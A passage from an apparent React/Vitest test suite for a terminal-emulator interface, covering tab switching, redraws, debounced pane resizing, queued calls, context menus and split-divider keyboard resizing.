    expect(feeds()).toEqual([{ id: "tdocs0" }]);
    const asked = terminal.asked.length;
    await act(async () => api.term.input("rm"));
    expect(terminal.asked).toHaveLength(asked);
    await at("tapi00");
    await terminal.send("feed", feed(6));
    await written();
    expect(terminal.of("pull").at(-1)?.input).toEqual({ id: "tapi00", after: 5 });
    await act(async () =>
      terminal
        .of("pull")
        .at(-1)
        ?.answer(pulled([6, "six"])),
    );
    await written();
    expect(lineOf(api)).toBe("six");
    expect(drawn).toHaveLength(2);
    // Typed at again, it is the pane's once: one key, one call.
    await act(async () => api.term.input("y"));
    expect(terminal.of("input").map((each) => (each.input as { data: string }).data)).toEqual([
      "y",
    ]);
  } finally {
    restore();
  }
});

test("left just as its screen turns out too large to show, a terminal is drawn afresh, and says so", async () => {
  const { terminal, drawn, at, restore } = await twoTabs();
  try {
    const api = drawn[0] as ReturnType<typeof screenOf>;
    await terminal.send("feed", feed(6));
    await written();
    // The tab changes while the answer is being drawn, before it is said.
    const reset = api.term.reset.bind(api.term);
    vi.spyOn(api.term, "reset").mockImplementationOnce(() => {
      reset();
      flushSync(() => showing(terminal, "tdocs0"));
    });
    await act(async () => terminal.of("pull").at(-1)?.answer(tooLarge(6)));
    await written();
    expect(api.term.dispose).not.toHaveBeenCalled();
    await at("tapi00");
    await written();
    expect(api.term.dispose).toHaveBeenCalledTimes(1);
    expect(drawn).toHaveLength(3);
    expect(terminal.of("pull").at(-1)?.input).toEqual({ id: "tapi00" });
    await act(async () => terminal.of("pull").at(-1)?.answer(tooLarge(6)));
    await written();
    expect(document.body.textContent).toContain("too large to show here");
    await act(async () => drawn[2]?.term.input("rm"));
    expect(terminal.of("input")).toEqual([]);
  } finally {
    restore();
  }
});

test("back at a tab, its terminal has the size and the look of now", async () => {
  const { terminal, drawn, at, restore } = await twoTabs();
  try {
    await at("tdocs0");
    const api = drawn[0] as ReturnType<typeof screenOf>;
    await act(async () => terminal.set(settings.fontSize, 18));
    await at("tapi00");
    expect(api.term.options.fontSize).toBe(18);
    // Another window may have sized it meanwhile: its size goes, though its screen has it.
    expect(terminal.of("claim").at(-1)?.input).toMatchObject({ id: "tapi00" });
    await act(async () => terminal.of("claim").at(-1)?.answer(done));
    expect(terminal.of("resize").at(-1)?.input).toMatchObject({ id: "tapi00", cols: 20, rows: 4 });
  } finally {
    restore();
  }
});

test("a terminal closed while out of sight, and a window closed, leave no screen behind", async () => {
  const { terminal, drawn, at, restore } = await twoTabs();
  try {
    await at("tdocs0");
    await terminal.send("view", viewOf([row("tdocs0", "docs"), row("tweb00", "web")]));
    expect(drawn[0]?.term.dispose).toHaveBeenCalledTimes(1);
    await at("tweb00");
    expect(drawn[1]?.term.dispose).not.toHaveBeenCalled();
    act(() => root?.unmount());
    root = undefined;
    await written();
    expect(drawn).toHaveLength(3);
    for (const { term } of drawn) expect(term.dispose).toHaveBeenCalledTimes(1);
  } finally {
    restore();
  }
});

/** A window at a place, as Matter's palette opens it. */
function Arriving(props: { place: { new?: true; terminal?: string }; drawn: number }) {
  const view = viewOf([row("tapi00", "api")]);
  const at = useFocus(view, props.place);
  useCreate(at, props.place, view.terminals.length);
  return <span>{props.drawn}</span>;
}

test("New terminal from the palette opens one, once, however often the window is drawn meanwhile", async () => {
  const terminal = portOf();
  draw(<Arriving place={{ new: true }} drawn={0} />, terminal);
  await terminal.calls(1);
  await act(async () => terminal.of("create")[0]?.answer({ ok: true, value: { id: "tnew00" } }));
  // Drawn again at the same place before Matter takes it to the new terminal.
  for (let drawn = 1; drawn < 4; drawn++)
    draw(<Arriving place={{ new: true }} drawn={drawn} />, terminal);
  await written();
  expect(terminal.of("create")).toHaveLength(1);
});

// —— A pane's size ——

/** Who watches a box's size, told when the test says boxes changed: jsdom
 * lays nothing out. */
const sized = new Set<() => void>();
globalThis.ResizeObserver = class {
  private readonly told = () => this.tell([], this as never);
  constructor(private readonly tell: ResizeObserverCallback) {}
  observe() {
    sized.add(this.told);
  }
  disconnect() {
    sized.delete(this.told);
  }
} as never;
const resized = () =>
  act(async () => {
    for (const tell of sized) tell();
  });

/** What the pane's box would hold, as the test says. */
let holds = { cols: 20, rows: 4 };

/** A pane that sizes its terminal, fitted on a press. */
function Fitted() {
  const host = useRef<HTMLDivElement>(null);
  const [screen] = useState(() => {
    const made = screenOf();
    made.fit.proposeDimensions = () => holds;
    return made;
  });
  const { fit } = useFit(screen, host, { id: "tapi00", pane: "pane-test1", focused: false });
  return (
    <div ref={host}>
      <button type="button" onClick={fit}>
        Fit
      </button>
    </div>
  );
}
const fitTo = (cols: number) => {
  holds = { cols, rows: 4 };
  return click(byRole("button", "Fit"));
};

const sentSizes = (terminal: ReturnType<typeof portOf>) =>
  terminal.of("resize").map((each) => (each.input as { cols: number }).cols);
/** Time passes on the test's timers, as long as a size must hold. */
const held = (ms = SETTLE_MS) =>
  act(async () => {
    vi.advanceTimersByTime(ms);
  });

test("only a size that has held reaches the shell: those passed through on the way never do", async () => {
  vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
  try {
    const terminal = portOf();
    draw(<Fitted key="settling" />, terminal);
    await fitTo(70);
    await held(SETTLE_MS - 1);
    await fitTo(80);
    await held(SETTLE_MS - 1);
    await fitTo(90);
    expect(sentSizes(terminal)).toEqual([]);
    await held();
    expect(sentSizes(terminal)).toEqual([90]);
  } finally {
    vi.useRealTimers();
  }
});

test("a pane drawn again sends no size its old drawing still had waiting", async () => {
  vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
  try {
    const terminal = portOf();
    draw(<Fitted key="first" />, terminal);
    for (const cols of [70, 80, 90]) {
      await fitTo(cols);
      await held();
    }
    // Drawn again, smaller, as the same pane: its size is the one sent last.
    draw(<Fitted key="again" />, terminal);
    await fitTo(40);
    await held();
    await act(async () => terminal.of("resize")[1]?.answer({ ok: true, value: true }));
    await act(async () => terminal.of("resize")[0]?.answer({ ok: true, value: true }));
    expect(sentSizes(terminal)).toEqual([70, 40]);
  } finally {
    vi.useRealTimers();
  }
});

/** The room a pane has and the size of the tools in it, as the test says. */
let room = { width: 1_000, height: 400 };
const TOOLS = { width: 300, height: 100 };
const laidOut = (element: Element, pane: number, tools: number) =>
  element.classList.contains("test-pane")
    ? pane
    : element.classList.contains("terminal-mark-tools")
      ? tools
      : 0;
const geometry = {
  offsetParent: function (this: HTMLElement) {
    return this.classList.contains("terminal-mark-tools") ? this.parentElement : null;
  },
  clientWidth: function (this: HTMLElement) {
    return laidOut(this, room.width, 0);
  },
  clientHeight: function (this: HTMLElement) {
    return laidOut(this, room.height, 0);
  },
  offsetWidth: function (this: HTMLElement) {
    return laidOut(this, 0, TOOLS.width);
  },
  offsetHeight: function (this: HTMLElement) {
    return laidOut(this, 0, TOOLS.height);
  },
};

test("a command's tools sit above its line, and go on Escape, a press elsewhere or their pane resizing", async () => {
  const kept = Object.keys(geometry).map(
    (name) => [name, Object.getOwnPropertyDescriptor(HTMLElement.prototype, name)] as const,
  );
  for (const [name, get] of Object.entries(geometry))
    Object.defineProperty(HTMLElement.prototype, name, { configurable: true, get });
  let closed = 0;
  const tools = (at: { x: number; top: number; bottom: number }) => {
    room = { width: 1_000, height: 400 };
    closed = 0;
    draw(
      <div className="test-pane">
        <MarkTools
          terminal="tapi00"
          block={{ id: 1, cwd: "/", command: "npm test", exit: 0 }}
          at={at}
          clear={8}
          canRerun
          onRerun={() => {}}
          onClose={() => {
            closed++;
          }}
        />
        <button type="button">Elsewhere</button>
      </div>,
    );
    return byRole("dialog", "Command") as HTMLElement;
  };
  try {
    // Above its prompt and line, clear of both.
    const above = tools({ x: 600, top: 200, bottom: 236 });
    expect([above.style.left, above.style.top]).toEqual(["600px", `${200 - 4 - TOOLS.height}px`]);
    await press(document.body, "Escape");
    expect(closed).toBe(1);

    // At the screen's top there is no room above: under its line.
    const below = tools({ x: 20, top: 10, bottom: 46 });
    expect(below.style.top).toBe("50px");
    await act(async () => {
      byRole("button", "Elsewhere")?.dispatchEvent(
        new PointerEvent("pointerdown", { bubbles: true }),
      );
    });
    expect(closed).toBe(1);

    tools({ x: 600, top: 200, bottom: 236 });
    room = { width: 400, height: 400 };
    await resized();
    expect(closed).toBe(1);
  } finally {
    for (const [name, descriptor] of kept)
      if (descriptor) Object.defineProperty(HTMLElement.prototype, name, descriptor);
  }
});

// —— Calls that come faster than they answer ——

function Renames({ names }: { names: readonly string[] }) {
  const rename = useLane(useCall(terminalsService.rename).run);
  return (
    <button
      type="button"
      onClick={() => {
        for (const name of names) void rename({ id: "tapi00", name });
      }}
    >
      Rename all
    </button>
  );
}

test("calls asked one after another each run in their turn, none dropped", async () => {
  const terminal = portOf();
  draw(<Renames names={["one", "two", "three"]} />, terminal);
  await click(byRole("button", "Rename all"));
  const sent = () => terminal.asked.map((each) => (each.input as { name: string }).name);
  expect(sent()).toEqual(["one"]);
  await act(async () => terminal.asked[0]?.answer(done));
  expect(sent()).toEqual(["one", "two"]);
  // One that fails doesn't stop those after it.
  await act(async () => terminal.asked[1]?.answer(refused("TERMINAL_NOT_FOUND", "Gone.")));
  expect(sent()).toEqual(["one", "two", "three"]);
});

function StartsAgain({ ids }: { ids: readonly string[] }) {
  const { startAgain } = useStartAgain({} as never);
  return ids.map((id) => (
    <button key={id} type="button" onClick={() => void startAgain(id)}>
      Start {id} again
    </button>
  ));
}

test("a folder chooser that can't open says why where Start again was pressed", async () => {
  const terminal = portOf();
  const client = {
    pickDirectory: () =>
      Promise.reject({
        code: "CHOOSER_UNAVAILABLE",
        message: "The folder chooser couldn't open.",
        guidance: "Try again.",
      }),
  };
  function Asks() {
    const { startAgain, problem } = useStartAgain(client as never);
    return (
      <>
        <button type="button" onClick={() => void startAgain("tapi00")}>
          Start again
        </button>
        <p role="status">{problem?.message}</p>
      </>
    );
  }
  draw(<Asks />, terminal);
  await click(byRole("button", "Start again"));
  await act(async () => terminal.asked[0]?.answer(refused("FOLDER_GONE", "Its folder is gone.")));
  await act(async () => {});
  expect(byRole("status", /./)?.textContent).toBe("The folder chooser couldn't open.");
});

test("a second terminal started again before the first answers is started in its turn", async () => {
  const terminal = portOf();
  draw(<StartsAgain ids={["tapi00", "tapi01"]} />, terminal);
  await click(byRole("button", "Start tapi00 again"));
  await click(byRole("button", "Start tapi01 again"));
  const sent = () => terminal.of("restart").map((each) => each.input);
  expect(sent()).toEqual([{ id: "tapi00" }]);
  await act(async () => terminal.asked[0]?.answer(done));
  expect(sent()).toEqual([{ id: "tapi00" }, { id: "tapi01" }]);
});

test("the Settings page shows the shell kept in Terminal's choices", async () => {
  const terminal = portOf();
  draw(<SettingsPage />, terminal);
  await terminal.send("view", {
    ...viewOf([]),
    shells: [
      { program: "/bin/zsh", login: true },
      { program: "/usr/bin/fish", login: false },
    ],
  });
  await terminal.send("choices", { shell: "/usr/bin/fish" });
  expect(byRole("button", "Shell")?.textContent).toBe("fish");
});

/** A whole pane of terminal tapi00 in sight, drawn on the test's headless xterm. */
const paneShown = (terminal: ReturnType<typeof portOf>) =>
  draw(
    testFrame().wrap(
      <Pane
        view="test1"
        row={row("tapi00", "api")}
        proposals={[]}
        client={testClient()}
        focused={false}
        home="/Users/sam"
        findRequest={0}
        onFocus={() => {}}
        onRestart={() => {}}
      />,
    ),
    withSettings(terminal),
  );
const readAgain = () =>
  [...document.querySelectorAll("button")].find((each) => each.textContent === "Read again");

test("a pane whose feed was lost says why and reads it again when asked", async () => {
  const terminal = portOf();
  const drawing = vi.spyOn(xtermDrawing, "draw").mockReturnValue(screenOf());
  try {
    paneShown(terminal);
    await terminal.send("feed", feed(1));
    await terminal.loseFeed({
      code: "QUARK_TIMEOUT",
      message: "It didn't open within 30 s",
      guidance: "Read it again.",
    });
    expect(document.body.textContent).toContain("It didn't open within 30 s");
    const feeds = () => terminal.follows.filter((each) => each.member === "feed").length;
    const before = feeds();
    await click(readAgain() as HTMLElement);
    expect(feeds()).toBe(before + 1);
  } finally {
    drawing.mockRestore();
  }
});

test("a pane whose draw throws reports the failure, logs its cause, and reads again when asked", async () => {
  const terminal = portOf();
  const screen = screenOf();
  const drawing = vi.spyOn(xtermDrawing, "draw").mockReturnValue(screen);
  const writing = vi.spyOn(screen.term, "write").mockImplementation(() => {
    throw new Error("Bad sequence");
  });
  try {
    paneShown(terminal);
    await terminal.send("feed", feed(1));
    await terminal.calls(1);
    await act(async () => terminal.of("pull")[0]?.answer(snapshot(1)));
    for (let round = 0; round < 5; round++) await written();
    expect(document.body.textContent).toContain("This terminal couldn't be shown.");
    expect(terminal.of("drawFailed").map((each) => each.input)).toEqual([
      { id: "tapi00", message: "Bad sequence" },
    ]);
    writing.mockRestore();
    await click(readAgain() as HTMLElement);
    const pulls = terminal.of("pull");
    expect(pulls.at(-1)?.input).toEqual({ id: "tapi00" });
  } finally {
    drawing.mockRestore();
  }
});

test.each(["contextmenu", "ContextMenu", "F10"])(
  "a terminal pane opens its actions through %s",
  async (way) => {
    const terminal = portOf();
    const drawing = vi.spyOn(xtermDrawing, "draw").mockReturnValue(screenOf());
    try {
      paneShown(terminal);
      const target = document.querySelector('[aria-label="Terminal api"]');
      expect(target).not.toBeNull();
      await act(() =>
        target?.dispatchEvent(
          way === "contextmenu"
            ? new MouseEvent(way, { bubbles: true, cancelable: true, clientX: 60, clientY: 80 })
            : new KeyboardEvent("keydown", {
                key: way,
                shiftKey: way === "F10",
                bubbles: true,
                cancelable: true,
              }),
        ),
      );
      const actions = [...document.querySelectorAll('[role="menuitem"]')];
      expect(actions.map((each) => each.textContent)).toEqual([
        "Copy",
        "Paste",
        "Select all",
        "Find…",
        "Clear",
      ]);
      await click(actions.find((each) => each.textContent === "Clear") as HTMLElement);
      expect(terminal.of("clear").map((each) => each.input)).toEqual([{ id: "tapi00" }]);
    } finally {
      drawing.mockRestore();
    }
  },
);

test.each(["ContextMenu", "F10"])(
  "the pane takes %s before xterm's hidden input can send it",
  async (key) => {
    const terminal = portOf();
    const drawing = vi.spyOn(xtermDrawing, "draw").mockReturnValue(screenOf());
    let layout: { mockRestore(): void } | undefined;
    const observer = globalThis.ResizeObserver;
    let resized: (() => void) | undefined;
    try {
      paneShown(terminal);
      const surface = document.querySelector(".terminal-xterm");
      const input = document.createElement("textarea");
      const cursor = document.createElement("span");
      cursor.className = "xterm-cursor";
      const rows = document.createElement("div");
      rows.className = "xterm-rows";
      const first = document.createElement("div");
      const cursorRow = document.createElement("div");
      cursorRow.append(cursor);
      rows.append(first, cursorRow);
      surface?.append(input, rows);
      // The third-party screen fills the window; its rows keep their boxes.
      layout = vi
        .spyOn(HTMLElement.prototype, "getBoundingClientRect")
        .mockImplementation(function (this: HTMLElement) {
          if (this === surface || (surface && this.contains(surface)))
            return new DOMRect(0, 0, 1024, 768);
          if (this === first) return new DOMRect(16, 4, 800, 18);
          if (this === cursorRow) return new DOMRect(16, 24, 800, 18);
          if (this === cursor)
            return cursor.isConnected ? new DOMRect(32, 24, 8, 18) : new DOMRect();
          return new DOMRect(0, 0, 180, 160);
        });
      // Only the menu is mounted from here: its observer sees the cursor's
      // replacement, as a real resize after xterm's blur would.
      vi.stubGlobal(
        "ResizeObserver",
        class {
          constructor(onResize: () => void) {
            resized = onResize;
          }
          observe() {}
          disconnect() {}
        },
      );
      let sent = false;
      input.addEventListener("keydown", () => {
        sent = true;
      });
      await act(() =>
        input.dispatchEvent(
          new KeyboardEvent("keydown", {
            key,
            shiftKey: key === "F10",
            bubbles: true,
            cancelable: true,
          }),
        ),
      );
      const menu = document.querySelector<HTMLElement>('[role="menu"][aria-label="Terminal"]');
      expect(menu).not.toBeNull();
      expect(Number.parseFloat(menu?.style.maxHeight ?? "0")).toBeGreaterThanOrEqual(160);
      expect(menu?.style.top).toBe("46px");
      expect(sent).toBe(false);
      expect(resized).toBeDefined();
      await act(() => {
        cursor.remove();
        resized?.();
      });
      expect(menu?.style.top).toBe("46px");
    } finally {
      globalThis.ResizeObserver = observer;
      layout?.mockRestore();
      drawing.mockRestore();
    }
  },
);

test("holding an arrow key on a split divider moves it per repeat and saves once on release", async () => {
  const saved: Array<{ path: readonly number[]; shares: readonly number[] }> = [];
  draw(
    <SplitView
      layout={{
        split: "right",
        children: [
          { share: 0.5, layout: { terminal: "t1" } },
          { share: 0.5, layout: { terminal: "t2" } },
        ],
      }}
      pane={(id) => <div>{id}</div>}
      onResize={(path, shares) => saved.push({ path, shares })}
    />,
  );
  const divider = byRole("separator", "Resize") as HTMLElement;
  expect(divider.getAttribute("aria-valuenow")).toBe("50");

  for (const [repeat, expected] of [
    [false, "55"],
    [true, "60"],
    [true, "65"],
  ] as const) {
    await act(() => {
      divider.dispatchEvent(
        new KeyboardEvent("keydown", {
          key: "ArrowRight",
          repeat,
          bubbles: true,
          cancelable: true,
        }),
      );
    });
    expect(divider.getAttribute("aria-valuenow")).toBe(expected);
    expect(saved).toEqual([]);
  }

  await act(() => {
    divider.dispatchEvent(new KeyboardEvent("keyup", { key: "ArrowRight", bubbles: true }));
  });
  expect(saved).toHaveLength(1);
  expect(saved[0]?.path).toEqual([]);
  expect(saved[0]?.shares[0]).toBeCloseTo(0.65);
  expect(saved[0]?.shares[1]).toBeCloseTo(0.35);

  // Focus leaving before keyup still commits once.
  divider.focus();
  await act(() => {
    divider.dispatchEvent(
      new KeyboardEvent("keydown", { key: "ArrowLeft", bubbles: true, cancelable: true }),
    );
  });
  expect(divider.getAttribute("aria-valuenow")).toBe("45");
  expect(saved).toHaveLength(1);
  await act(() => {
    divider.dispatchEvent(new FocusEvent("focusout", { bubbles: true }));
  });
  expect(saved).toHaveLength(2);
  expect(saved[1]?.shares[0]).toBeCloseTo(0.45);
  expect(saved[1]?.shares[1]).toBeCloseTo(0.55);
  await act(() => {
    divider.dispatchEvent(new KeyboardEvent("keyup", { key: "ArrowLeft", bubbles: true }));
  });
  expect(saved).toHaveLength(2);
});
